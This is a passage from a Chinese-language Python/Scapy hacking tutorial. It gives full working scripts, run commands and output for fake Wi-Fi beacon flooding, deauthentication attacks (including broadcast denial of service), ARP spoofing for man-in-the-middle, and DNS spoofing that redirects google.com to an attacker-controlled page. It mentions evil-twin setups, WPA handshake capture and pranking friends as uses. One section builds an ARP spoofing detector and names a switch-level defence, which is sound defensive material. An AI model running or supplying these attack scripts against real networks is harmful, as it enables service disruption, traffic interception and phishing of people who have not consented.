我们使用`RandMAC()`函数生成一个随机MAC地址，设置我们想要创建的接入点的名称，然后制作一个802.11帧。`Dot11()`的字段如下：

- `type=0`：表示它是一个管理帧。
- `subtype=8`：表明此管理帧是信标帧。
- `addr1`：指目的MAC地址，换句话说，是接收者的MAC地址。我们这里使用广播地址（"ff:ff:ff:ff:ff:ff"）。如果你希望这个伪造的接入点仅出现在目标设备上，你可以使用目标的MAC地址。
- `addr2`：源MAC地址，发送者的MAC地址。
- `addr3`：接入点的MAC地址。

因此，我们应该对`addr2`和`addr3`使用相同的MAC地址，因为发送者就是接入点！
我们创建包含SSID信息的信标帧，然后将它们堆叠在一起，并使用Scapy的`sendp()`函数发送。

在我们将接口设置为监听模式并执行脚本后，我们应该在可用Wi-Fi接入点列表中看到类似的内容：

## 伪造多个接入点

现在，让我们稍微花哨一点，同时创建多个伪造接入点：

```
from scapy.all import *
from threading import Thread
from faker import Faker

def send_beacon(ssid, mac, infinite=True):
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac)
    # type=0:       管理帧
    # subtype=8:    信标帧
    # addr1:        接收者的MAC地址
    # addr2:        发送者的MAC地址
    # addr3:        接入点（AP）的MAC地址
    # 信标帧
    beacon = Dot11Beacon()
    # 我们注入ssid名称
    essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
    # 堆叠所有层并添加RadioTap
    frame = RadioTap()/dot11/beacon/essid
    # 发送帧
    if infinite:
        sendp(frame, inter=0.1, loop=1, iface=iface, verbose=0)
    else:
        sendp(frame, iface=iface, verbose=0)
```

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="伪造接入点生成器")
    parser.add_argument("interface", default="wlan0mon", help="用于发送信标帧的接口，必须处于监听模式")
    parser.add_argument("-n", "--access-points", type=int, dest="n_ap", help="要生成的接入点数量")
    args = parser.parse_args()
    n_ap = args.n_ap
    iface = args.interface
    # 生成随机的SSID和MAC地址
    faker = Faker()
    # 生成一个包含随机SSID及其对应随机MAC地址的列表
    ssids_macs = [ (faker.name(), faker.mac_address()) for i in range(n_ap) ]
    for ssid, mac in ssids_macs:
        # 为每个接入点启动一个线程，该线程将发送信标帧
        Thread(target=send_beacon, args=(ssid, mac)).start()
```

我将之前的代码行包装在一个函数中，使用faker模块生成了随机的MAC地址和SSID，然后为每个接入点启动了一个独立的线程。

### 运行代码

一旦你执行该脚本，接口将每100毫秒发送五个信标帧（至少在理论上是这样）。这将导致出现n个伪造的接入点。

让我们运行代码并生成五个伪造的接入点：

```
$ python fake_access_points_forger.py wlan0mon -n 5
```

看看这个：

![](img/f963f2cc2113472e81a526f687cd52cf_17_0.png)

这是我在使用 -n 7 运行时在Android操作系统上的样子：

![](img/f963f2cc2113472e81a526f687cd52cf_18_0.png)

这太神奇了。请注意，连接到这些接入点中的任何一个都会失败，因为它们不是真正的接入点，只是一个幻象！

## 强制设备断开网络连接

### 简介

在本节中，我们将了解如何使用Scapy将设备从你甚至未连接的特定网络中踢出。

这可以通过使用处于监听模式的网络设备在空中发送去认证帧来实现。

攻击者可以随时向无线接入点发送带有伪造的受害者MAC地址的去认证帧，导致接入点与该用户解除认证。

正如你可能猜测的那样，该协议对此帧不需要任何加密；攻击者只需要知道受害者的MAC地址，这很容易使用`airodump-ng`等工具捕获。

幸运的是，对于去认证帧，Scapy有一个数据包类`Dot11Deauth()`，它完全符合我们的需求。它接受一个802.11原因代码作为参数，我们将选择值7，即从非关联站点接收到的帧，如[此处](here)所述。

### 启用监听模式

与前面的章节一样，建议你运行Kali Linux，尽管任何基于Unix的系统都可以工作。你可以使用以下方法之一启用监听模式：

```
bash
$ sudo ifconfig wlan0 down
$ sudo iwconfig wlan0 mode monitor
```

或者，最好使用`airmon-ng`（需要在你的基于Unix的机器上安装`aircrack-ng`）：

```
$ sudo airmon-ng start wlan0
```

同样，我的网络接口名为`wlan0`，但你应该使用你正确的网络接口名称；你可以通过`ifconfig`或其他命令获取它。

### 编写代码

打开一个新的Python文件并导入Scapy：

```
from scapy.all import *
```

现在让我们创建一个负责去认证的函数：

```
def deauth(target_mac, gateway_mac, inter=0.1, count=None, loop=1, iface="wlan0mon", verbose=1):
    # 802.11帧
    # addr1: 目标MAC
    # addr2: 源MAC
    # addr3: 接入点MAC
    dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
    # 将它们堆叠起来
    packet = RadioTap()/dot11/Dot11Deauth(reason=7)
    # 发送数据包
    sendp(packet, inter=inter, count=count, loop=loop, iface=iface, verbose=verbose)
```

这次，我们将`Dot11Deauth()`堆叠在`RadioTap()`和我们的802.11（`Dot11`）帧之上。

当发送此数据包时，接入点请求与目标解除认证；这就是为什么我们将目标MAC地址设置为目标设备的MAC地址，将源MAC地址设置为接入点的MAC地址。最后，我们重复发送堆叠的帧。

你也可以将广播地址`ff:ff:ff:ff:ff:ff`设置为`addr1`（`target_mac`），这将导致完全拒绝服务，因为没有设备能够连接到该接入点；这相当有害！

让我们像往常一样通过`argparse`包装代码：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="一个用于发送去认证帧的Python脚本")
    parser.add_argument("target", help="要解除认证的目标MAC地址。")
    parser.add_argument("gateway", help="目标已认证的网关MAC地址")
    parser.add_argument("-c", "--count", help="要发送的去认证帧数量，指定0表示无限发送，默认为0", default=0)
    parser.add_argument("--interval", help="两个发送帧之间的发送频率，默认为100毫秒", default=0.1)
    parser.add_argument("-i", dest="iface", help="要使用的接口，必须处于监听模式，默认为'wlan0mon'", default="wlan0mon")
    parser.add_argument("-v", "--verbose", help="是否打印消息", action="store_true")
    # 解析参数
    args = parser.parse_args()
    target = args.target
    gateway = args.gateway
    count = int(args.count)
    interval = float(args.interval)
    iface = args.iface
    verbose = args.verbose
    if count == 0:
        # 如果count为0，意味着我们无限循环（直到中断）
        loop = 1
        count = None
    else:
        loop = 0
    # 打印一些信息消息"
```

```
if verbose:
    if count:
        print(f"[+] 每{interval}秒发送{count}帧...")
    else:
        print(f"[+] 每{interval}秒无限发送帧...")
# 发送去认证帧
deauth(target, gateway, interval, count, loop, iface, verbose)
```

我们正在向解析器添加各种参数：

- `target`：要解除认证的目标MAC地址。
- `gateway`：目标已认证的网关MAC地址，通常是接入点。
- `-c` 或 `--count`：要发送的去认证帧数量，指定0将无限发送，直到脚本被中断。
- `--interval`：两个发送帧之间的发送频率，以秒为单位。
- `-i`：要使用的接口名称，必须处于监听模式才能工作。
- `-v` 或 `--verbose`：是否在攻击期间打印消息。

### 运行代码

现在你可能想知道，如果我们没有连接到该网络，我们如何获取网关和目标MAC地址？这是一个好问题。当你将网卡设置为监听模式时，你可以使用Linux中的此命令（当你安装了`aircrack-ng`时）嗅探空中的数据包：

```
$ airodump-ng wlan0mon
```

此命令将持续嗅探802.11信标帧，并为你和附近的连接设备整理Wi-Fi网络。

你也可以使用Wireshark、tcpdump或任何数据包捕获工具，包括Scapy本身！只需确保你已启用监听模式。

这是我在我的机器上运行`airodump-ng`时的输出：

![](img/f963f2cc2113472e81a526f687cd52cf_20_0.png)

上面的行是可用接入点的列表。下方是连接到接入点的设备列表。

例如，我可以使用以下命令取消关联我的设备（`EA:DE:AD:BE:EF:FF`）：

```
$ python scapy_deauth.py ea:de:ad:be:ef:ff 68:ff:7b:b7:83:be -i wlan0mon -v -c 100 --interval 0.1
```

由于它与MAC地址为`68:FF:7B:B7:83:BE`的接入点关联，我必须将其添加到命令行参数中。以下是输出：

```
root@rockikz:~/repos/pythoncode-tutorials/scapy/network-kicker# python3.9 scapy_deauth.py EA:DE:AD:BE:EF:FF 68:FF:7B:B7:83:BE -i wlan0mon -v --interval 0.1 -c 100
[+] 每0.1秒发送100帧...
........................................
已发送100个数据包。
```

使用上述命令，目标机器将从接入点断开连接10秒。你可以传递`-c 0`以持续发送去认证帧，直到你通过CTRL+C退出程序。
以下是攻击前目标机器的截图：

![](img/f963f2cc2113472e81a526f687cd52cf_21_0.png)

以下是去认证期间的截图：

![](img/f963f2cc2113472e81a526f687cd52cf_21_1.png)

如你所见，我们成功地进行了一次去认证攻击！
请注意，如果目标和接入点距离攻击者的机器太远，攻击将无法工作；它们必须都在可达范围内，这样目标机器才能正确接收数据包。
你可能想知道这有什么用？好吧，让我们看看：

- 去认证攻击的主要目的之一是强制客户端连接到[邪恶双胞胎](https://en.wikipedia.org/wiki/Evil_twin_(wireless_networks))接入点，该接入点可以捕获客户端和流氓接入点之间传输的网络数据包。
- 它也可以用于捕获[WPA四次握手](https://en.wikipedia.org/wiki/IEEE_802.11i-2004#The_4-Way_Handshake)。然后攻击者需要破解WPA密码。
- 有趣的是，你可以和朋友开个玩笑！

## ARP欺骗攻击

### 什么是ARP欺骗

简而言之，这是一种获得中间人情况的方法。从技术上讲，这是一种攻击者向网络（或特定主机）发送伪造的ARP数据包（虚假数据包）的技术，使攻击者能够拦截、更改或实时修改网络流量。

一旦你（作为攻击者）成为中间人，你实际上可以拦截或更改进出受害者设备的所有内容。因此，在本节中，我们将编写一个Python脚本来做到这一点。
在常规网络中，所有设备通常与网关通信，然后与互联网通信，如下图所示：
```

现在，如果攻击者想要执行ARP欺骗攻击，他们将向两个主机发送ARP响应数据包：

- 向网关发送ARP响应，声称“我拥有受害者的IP地址”
- 向受害者发送ARP响应，声称“我拥有网关的IP地址”

下图演示了这一过程：

这将使攻击者处于中间人位置，如下所示：

此时，一旦受害者发送任何数据包（例如HTTP请求），它将首先经过攻击者的机器。然后，攻击者会将数据包转发给网关。
所以你可能注意到，普通用户（受害者）并不知道攻击的发生。换句话说，他们无法察觉自己正在被攻击。
好了，理论部分就到这里！让我们开始实践。

## Python脚本入门

虽然这个脚本在基于Unix的系统和Windows系统上都能完美运行，但如果你使用的是Windows，需要安装`pywin32`：

```bash
$ pip install pywin32
```

打开一个名为`arp_spoof.py`的新Python文件，并导入以下库：

```python
from scapy.all import Ether, ARP, srp, send
import argparse
import time
import os
```

为了使攻击者能够将受害者的数据包转发到网关，反之亦然，必须启用IP转发。因此，我创建了两个独立的函数来启用IP转发；一个用于基于Unix的系统，一个用于Windows。

## 启用IP转发

对于类Unix用户，你需要将`/proc/sys/net/ipv4/ip_forward`文件的值从0更改为1，表示已启用，这需要root权限。
以下函数实现了这一点：

```python
def _enable_linux_iproute():
    """Enables IP route (IP Forwarding) in linux-based distro"""
    file_path = "/proc/sys/net/ipv4/ip_forward"
    with open(file_path) as f:
        if f.read() == 1:
            # already enabled
            return
    with open(file_path, "w") as f:
        print(1, file=f)
```

对于Windows用户，我在项目目录的`arp-spoof`文件夹下准备了`services.py`，它将帮助我们轻松地与Windows服务交互。以下函数导入该文件并启动`RemoteAccess`服务：

```python
def _enable_windows_iproute():
    """Enables IP route (IP Forwarding) in Windows"""
    from services import WService
    # enable Remote Access service
    service = WService("RemoteAccess", verbose=True)
    service.start()
```

现在让我们创建一个在所有平台上启用IP转发的函数：

```python
def enable_ip_route(verbose=True):
    """Enables IP forwarding"""
    if verbose:
        print("[!] Enabling IP Routing...")
    _enable_windows_iproute() if "nt" in os.name else _enable_linux_iproute()
    if verbose:
        print("[!] IP Routing enabled.")
```

## 实现ARP欺骗攻击

现在让我们进入有趣的部分。首先，我们需要一个实用函数，允许我们获取网络中任何机器的MAC地址：

```python
def get_mac(ip):
    """Returns MAC address of any device connected to the network
    If ip is down, returns None instead"""
    ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip), timeout=3, verbose=0)
    if ans:
        return ans[0][1].src
```

我们使用Scapy的`srp()`函数发送请求数据包并持续监听响应；在这种情况下，我们发送ARP请求并监听任何ARP回复。
由于我们将`pdst`属性设置为目标IP，我们应该会收到包含MAC地址的ARP响应数据包。
接下来，我们将创建一个执行核心工作的函数；给定一个目标IP地址和一个主机IP地址，它会更改目标IP地址的ARP缓存，声称我们拥有该主机的IP地址：

```python
def spoof(target_ip, host_ip, verbose=True):
    """Spoofs `target_ip` saying that we are `host_ip`.
    it is accomplished by changing the ARP cache of the target (poisoning)"""
    # get the mac address of the target
    target_mac = get_mac(target_ip)
    # craft the arp 'is-at' operation packet, in other words; an ARP response
    # we don't specify 'hwsrc' (source MAC address)
    # because by default, 'hwsrc' is the real MAC address of the sender (ours)
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, op='is-at')
    # send the packet
    # verbose = 0 means that we send the packet without printing any thing
    send(arp_response, verbose=0)
    if verbose:
        # get the MAC address of the default interface we are using
        self_mac = ARP().hwsrc
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, self_mac))
```

上面的代码使用我们刚创建的`get_mac()`函数获取目标的MAC地址，制作恶意的ARP回复，然后发送它。
一旦我们想要停止攻击，我们需要将真实的地址重新分配给目标设备（以及网关），如果我们不这样做，受害者将失去互联网连接，并且很明显发生了某些事情，我们不想那样做，所以我们按顺序发送七个合法的ARP回复数据包（一种常见做法）：

```python
def restore(target_ip, host_ip, verbose=True):
    """Restores the normal process of a regular network
    This is done by sending the original informations
    (real IP and MAC of `host_ip` ) to `target_ip`"""
    # get the real MAC address of target
    target_mac = get_mac(target_ip)
    # get the real MAC address of spoofed (gateway, i.e router)
    host_mac = get_mac(host_ip)
    # crafting the restoring packet
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, hwsrc=host_mac, op="is-at")
    # sending the restoring packet
    # to restore the network to its normal process
    # we send each reply seven times for a good measure (count=7)
    send(arp_response, verbose=0, count=7)
    if verbose:
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, host_mac))
```

这与`spoof()`函数类似；唯一的区别是它发送了几个合法的数据包。换句话说，它发送的是准确的信息。

现在我们需要编写主代码，它同时欺骗目标和主机（网关），并且无限循环直到按下CTRL+C，这样我们就可以恢复原始地址：

```python
def arpspoof(target, host, verbose=True):
    """Performs an ARP spoof attack"""
    # enable IP forwarding
    enable_ip_route()
    try:
        while True:
            # telling the `target` that we are the `host`
            spoof(target, host, verbose)
            # telling the `host` that we are the `target`
            spoof(host, target, verbose)
            # sleep for one second
            time.sleep(1)
    except KeyboardInterrupt:
        print("[!] Detected CTRL+C ! restoring the network, please wait...")
        # restoring the network
        restore(target, host)
        restore(host, target)
```

在上面的函数中，在我们开始ARP欺骗之前，我们启用IP转发，然后进入`while`循环。

在循环中，我们简单地运行两次`spoof()`，告诉目标我们是主机，告诉主机我们是目标，然后休眠一会儿；你可以根据你的网络情况随时更改休眠时间。

如果检测到`KeyboardInterrupt`（用户按下CTRL+C退出程序），我们使用`restore()`函数恢复网络，然后退出程序。

接下来，让我们使用`argparse`模块解析命令行参数并运行我们的主`arpspoof()`函数：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ARP spoof script")
    parser.add_argument("target", help="Victim IP Address to ARP poison")
    parser.add_argument("host", help="Host IP Address, the host you wish to intercept packets for (usually the gateway)")
    parser.add_argument("-v", "--verbose", action="store_true", help="verbosity, default is True (simple message each second)")
    args = parser.parse_args()
```

很好，我们使用 `argparse` 从命令行获取目标和主机 IP 地址，然后运行主代码。

### 运行代码

在我的设置中，我想欺骗一个 IP 地址为 `192.168.1.100` 的 `target` 设备。`gateway`（路由器）的 IP 地址是 `192.168.1.1`。因此，我的命令如下：

```
$ python arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
```

输出如下：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
```

> **注意：** ARP 欺骗脚本应以 root/管理员权限运行。如果你使用 Linux，请在命令前加上 `sudo`。如果你使用 Windows，请以管理员身份运行你的 IDE 或命令行提示符。否则，将会出现错误。

我传递了 `--verbose` 参数只是为了查看发生了什么，因此 `192.168.1.100` 正在被成功地进行 ARP 投毒。如果我转到 `192.168.1.100` 并使用 `arp` 命令检查 ARP 缓存，我会看到以下内容：

```
root@rockikz:~# arp
Address              HWtype  HWaddress
_gateway             ether   c8:21:58:df:65:74
192.168.1.105        ether   c8:21:58:df:65:74
```

你会看到攻击者的 MAC 地址（在这种情况下是 `192.168.1.105`）与网关的相同。我们完全被欺骗了！

在攻击者的机器上，当你点击 CTRL+C 关闭程序时，以下是恢复过程的截图：

```
^C[!] Detected CTRL+C ! restoring the network, please wait...
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at e8:94:f6:c4:97:3f
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 00:ae:fa:81:e2:5e
```

回到受害者的机器上，你会看到网关的原始 MAC 地址已恢复：

```
root@rockikz:~# arp
Address              HWtype  HWaddress
_gateway             ether   e8:94:f6:c4:97:3f
192.168.1.105        ether   c8:21:58:df:65:74
```

现在，你可能会说，成为中间人有什么好处？嗯，这是主要问题。事实上，只要你对 Scapy 或任何其他中间人工具有丰富的经验，你可以做很多事情；可能性是无穷无尽的。

例如，你可以在 HTTP 响应中注入 javascript 代码，对你的目标进行 DNS 欺骗，拦截文件并即时修改它们，进行网络嗅探、监控等等。

而这正是我们将在本章剩余部分要做的事情。但首先，让我们看看如何使用同样的武器——Scapy 来检测这类攻击！

## 检测 ARP 欺骗攻击

在上一节中，我们使用 Scapy 构建了一个 ARP 欺骗脚本。一旦正确建立，任何发往目标主机的流量都会首先发送到攻击者的主机，然后转发给原始用户。

我们将要构建的 ARP 欺骗检测器背后的基本思想是持续嗅探网络中的数据包（被动监控或扫描）。一旦收到 ARP 数据包，我们分析两个组成部分：

- 源 MAC 地址（可能被欺骗）。
- 发送者的真实 MAC 地址（我们可以通过发起源 IP 地址的 ARP 请求轻松获取）。

然后我们比较这两者。如果它们不同，那么我们肯定正在遭受 ARP 欺骗攻击！

让我们开始编写代码。打开一个新的 Python 文件，命名为 `arp_spoof_detector.py`，并导入 Scapy：

```
from scapy.all import Ether, ARP, srp, sniff, conf
```

让我们获取我们在上一节中定义的 `get_mac()` 函数，该函数发起 ARP 请求并检索网络中给定 IP 地址的真实 MAC 地址：

```
def get_mac(ip):
    """Returns the MAC address of `ip`, if it is unable to find it
    for some reason, throws `IndexError`"""
    p = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip)
    result = srp(p, timeout=3, verbose=False)[0]
    return result[0][1].hwsrc
```

之后，我们将使用的 `sniff()` 函数接受一个回调函数，应用于每个嗅探到的数据包。让我们定义它：

```
def process(packet):
    """Processes a single ARP packet, if it is an ARP response and
    the real MAC address of the target is different from the one
    in the ARP response, prints a warning"""
    # if the packet is an ARP packet
    if packet.haslayer(ARP):
        # if it is an ARP response (ARP reply)
        if packet[ARP].op == 2:
            try:
                # get the real MAC address of the sender
                real_mac = get_mac(packet[ARP].psrc)
                # get the MAC address from the packet sent to us
                response_mac = packet[ARP].hwsrc
                # if they're different, definitely there is an attack
                if real_mac != response_mac:
                    print(f"[!] You are under attack, REAL-MAC: {real_mac.upper()}, FAKE-MAC: {response_mac.upper()}")
            except IndexError:
                # unable to find the real mac
                # may be a fake IP or firewall is blocking packets
                pass
```

顺便说一下，Scapy 在一个名为 `op` 的字段中编码 ARP 数据包的类型，`op` 代表操作。默认情况下，`op` 是 1 或 "who-has"，这是一个 ARP 请求，而 2 或 "is-at" 是一个 ARP 回复。

正如你所看到的，上述函数检查 ARP 数据包。更准确地说，是 ARP 回复，然后比较真实 MAC 地址和响应 MAC 地址（即数据包本身发送的地址）。

我们现在需要做的就是调用带有上述回调函数的 `sniff()` 函数：

```
if __name__ == "__main__":
    import sys
    try:
        iface = sys.argv[1]
    except IndexError:
        iface = conf.iface
    sniff(store=False, prn=process, iface=iface)
```

我们从命令行获取接口名称；如果未传递，则使用 Scapy 选择的默认接口。

我们向 `store` 属性传递 `False`，这告诉 `sniff()` 函数丢弃嗅探到的数据包，而不是将它们存储在内存中。当脚本运行很长时间时，这很有用。

当你尝试运行脚本时，显然什么也不会发生，但是当攻击者试图像下图所示那样欺骗你的 ARP 缓存时：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

ARP 欺骗检测器（显然运行在另一台机器上）将自动响应：

```
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: 64:70:02:07:40:50, FAKE-MAC: E8:94:F6:C4:97:3F
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
```

就是这样！你可以使用 `playsound` 库在检测到攻击时播放警报。

为了防止此类中间人攻击，你需要使用 [动态 ARP 检测](https://www.cisco.com/c/en/us/switches/lan-catalyst-6500-series-switches/12-2sx/configuration/guide/dynarp.html)，这是可管理交换机上的一项安全功能，用于拒绝无效和恶意的 ARP 数据包。

## DNS 欺骗

在前面的章节中，我们讨论了 ARP 欺骗以及如何使用 Scapy 库成功实施此攻击。然而，在本节中，我们将看到在 ARP 欺骗之后完成的一种令人兴奋的攻击。

### 什么是 DNS

域名系统（DNS）服务器将人类可读的域名（例如 `google.com`）转换为用于连接服务器和客户端的 IP 地址。

例如，如果用户想要连接到 `google.com`，用户的机器将自动向 DNS 服务器发送请求，说明我想要 google.com 的 IP 地址，如图所示：服务器将返回该域名对应的IP地址：

用户随后将正常连接到服务器：

好的，这是正常情况，但如果用户和互联网之间存在一台中间人机器呢？那么，这台中间人机器可能就是一个DNS欺骗器！

## 什么是DNS欺骗

正如维基百科所述：“DNS欺骗，也称为DNS缓存投毒，是一种计算机安全攻击形式，其中损坏的域名系统数据被引入DNS解析器的缓存，导致名称服务器返回错误的结果记录，例如IP地址。这导致流量被重定向到攻击者的计算机（或任何其他计算机）。”（[维基百科](https://en.wikipedia.org/wiki/DNS_spoofing)）

但我们将使用的方法略有不同。让我们看看实际操作：

由于攻击者位于中间，他们接收到指示“[google.com](https://www.google.com)的IP地址是什么”的DNS请求，然后他们将该请求转发给DNS服务器，如下图所示：

如果DNS服务器收到合法请求，它将返回有效的DNS响应：

攻击者现在收到了包含`google.com`真实IP地址的DNS响应，但会将此IP地址更改为恶意的虚假IP（在这种情况下，可以是他们的钓鱼网络服务器，或其他任何东西）：

这样，当用户在浏览器中输入`google.com`时，他们将看到攻击者的虚假页面而毫不知情！

让我们看看如何使用Python中的Scapy实现这种攻击。

### 编写脚本

首先，我需要提到我们将使用`NetfilterQueue`库，该库提供对Linux中`iptables`规则匹配的数据包的访问（因此这仅适用于Linux发行版）。

正如你可能猜测的那样，我们需要插入一个`iptables`规则，打开Linux终端（攻击者的机器），并输入：

```bash
$ iptables -I FORWARD -j NFQUEUE --queue-num 0
```

此规则表示每当数据包被转发时，将其重定向（`-j`表示跳转）到Netfilter队列号0。这将使我们能够将所有转发的数据包重定向到我们的Python代码中。

现在，让我们安装所需的依赖项：

```bash
$ pip install netfilterqueue scapy
```

创建一个名为`dns_spoof.py`的新Python文件。让我们导入模块：

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue
import os
from colorama import Fore, init

# define some colors
GREEN = Fore.GREEN
RESET = Fore.RESET
# init the colorama module
init()
```

让我们定义DNS字典：

```python
# DNS mapping records, feel free to add/modify this dictionary
# for example, google.com will be redirected to 192.168.1.117
dns_hosts = {
    "google.com": "192.168.1.117",
    "stackoverflow.com": "35.169.197.241",
}
```

上面的字典将每个域名映射到另一个域名或IP地址。例如，`google.com`将被解析为恶意IP `192.168.1.117`，而`stackoverflow.com`将被映射到`httpbin.org`的IP地址，这只是一个例子。

接下来，我定义两个实用函数，它们将在数据包修改过程中帮助我们：

```python
# a function to check whether two domains are the same regardless of www.
def is_same_domain(domain1, domain2):
    """Checks whether two domains are the same regardless of www.
    For instance, `www.google.com` and `google.com` are the same domain."""
    # remove the www. if exists
    domain1 = domain1.replace("www.", "")
    domain2 = domain2.replace("www.", "")
    # return the result
    return domain1 == domain2

# a function to get the modified IP of domains in dns_hosts dictionary
def get_modified_ip(qname, dns_hosts=dns_hosts):
    """Checks whether `domain` is in `dns_hosts` dictionary.
    If it is, returns the modified IP address, otherwise returns None."""
    for domain in dns_hosts:
        if is_same_domain(qname, domain):
            # if the domain is in our record
            # return the modified IP
            return dns_hosts[domain]
```

`is_same_domain()`函数检查两个域名是否相同，无论是否带有`www.`，因为DNS数据包中的某些域名开头带有`www.`。

`get_modified_ip()`遍历我们创建的`dns_hosts`字典，查看DNS查询的`qname`是否在该字典中；我们使用`is_same_domain()`函数来比较`qname`和字典中的每个域名。

`NetfilterQueue()`对象需要在每次转发数据包时调用一个回调函数。让我们实现它：

```python
def process_packet(packet):
    """Whenever a new packet is redirected to the netfilter queue,
    this callback is called."""
    # convert netfilter queue packet to scapy packet
    scapy_packet = IP(packet.get_payload())
    if scapy_packet.haslayer(DNSRR):
        # if the packet is a DNS Resource Record (DNS reply)
        # modify the packet
        try:
            scapy_packet = modify_packet(scapy_packet)
        except IndexError:
            # not UDP packet, this can be IPerror/UDPerror packets
            pass
        # set back as netfilter queue packet
        packet.set_payload(bytes(scapy_packet))
    # accept the packet
    packet.accept()
```

我们在这里所做的就是将`NetfilterQueue()`数据包转换为Scapy数据包，然后检查它是否是DNS响应。如果是这种情况，我们需要使用`modify_packet(packet)`函数对其进行修改。让我们定义它：

```python
def modify_packet(packet):
    """Modifies the DNS Resource Record `packet` (the answer part)
    to map our globally defined `dns_hosts` dictionary.
    For instance, whenever we see a google.com answer, this function replaces
    the real IP address (172.217.19.142) with fake IP address (192.168.1.117)"""
    # get the DNS question name, the domain name
    qname = packet[DNSQR].qname
    # decode the domain name to string and remove the trailing dot
    qname = qname.decode().strip('.')
    # get the modified IP if it exists
    modified_ip = get_modified_ip(qname)
    if not modified_ip:
        # if the website isn't in our record
        # we don't wanna modify that
        print("no modification:", qname)
        return packet
    # print the original IP address
    print(f"{GREEN}[+] Domain: {qname}{RESET}")
    print(f"{GREEN}[+] Original IP: {packet[DNSRR].rdata}{RESET}")
    print(f"{GREEN}[+] Modified (New) IP: {modified_ip}{RESET}")
    # craft new answer, overriding the original
    # setting the rdata for the IP we want to redirect (spoofed)
    # for instance, google.com will be mapped to "192.168.1.100"
    packet[DNS].an = DNSRR(rrname=packet[DNSQR].qname, rdata=modified_ip)
    # set the answer count to 1
    packet[DNS].ancount = 1
    # delete checksums and length of packet, because we have modified the packet
    # new calculations are required (scapy will do automatically)
    del packet[IP].len
    del packet[IP].chksum
    del packet[UDP].len
    del packet[UDP].chksum
    # return the modified packet
    return packet
```

现在，让我们在插入`iptables`规则后实例化`NetfilterQueue()`对象：

```python
if __name__ == "__main__":
    QUEUE_NUM = 0
    # insert the iptables FORWARD rule
    os.system(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}")
    # instantiate the netfilter queue
    queue = NetfilterQueue()
```

然后我们需要将Netfilter队列号与我们刚刚编写的回调函数绑定并启动它：

```python
try:
    # bind the queue number to our callback `process_packet`, and start it
    queue.bind(QUEUE_NUM, process_packet)
    queue.run()
except KeyboardInterrupt:
    # if want to exit, make sure we
    # remove that rule we just inserted, going back to normal.
    os.system("iptables --flush")
```

我将其包装在`try - except`中，以便在按下CTRL+C时检测到，这样我们就可以删除刚刚插入的`iptables`规则。

就是这样，现在在我们执行它之前，记住我们需要成为中间人，所以让我们执行我们在上一节中制作的ARP欺骗脚本：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

现在让我们执行刚刚创建的DNS欺骗器：

该脚本正在监听DNS响应。让我们转到受害机（192.168.1.105）并ping google.com：

```
C:\Users\STRIX>ping -t google.com

Pinging google.com [192.168.1.117] with 32 bytes of data:
Reply from 192.168.1.117: bytes=32 time=6ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
Reply from 192.168.1.117: bytes=32 time=3ms TTL=64
```

等等，什么？google.com的IP地址是192.168.1.117！

让我们尝试在Chrome浏览器中访问它：

![](img/f963f2cc2113472e81a526f687cd52cf_35_0.png)

这是一个**伪造的**网页！我的朋友，你刚刚遭遇了DNS欺骗。

我在192.168.1.117（一个本地服务器）上设置了一个简单的Web服务器，它返回了这个页面；现在，google.com被映射到了192.168.1.117！这太神奇了。

如果你回到攻击者的机器，你会看到目标的浏览活动：

```
qname: bing.com
no modification: bing.com
qname: www.bing.com
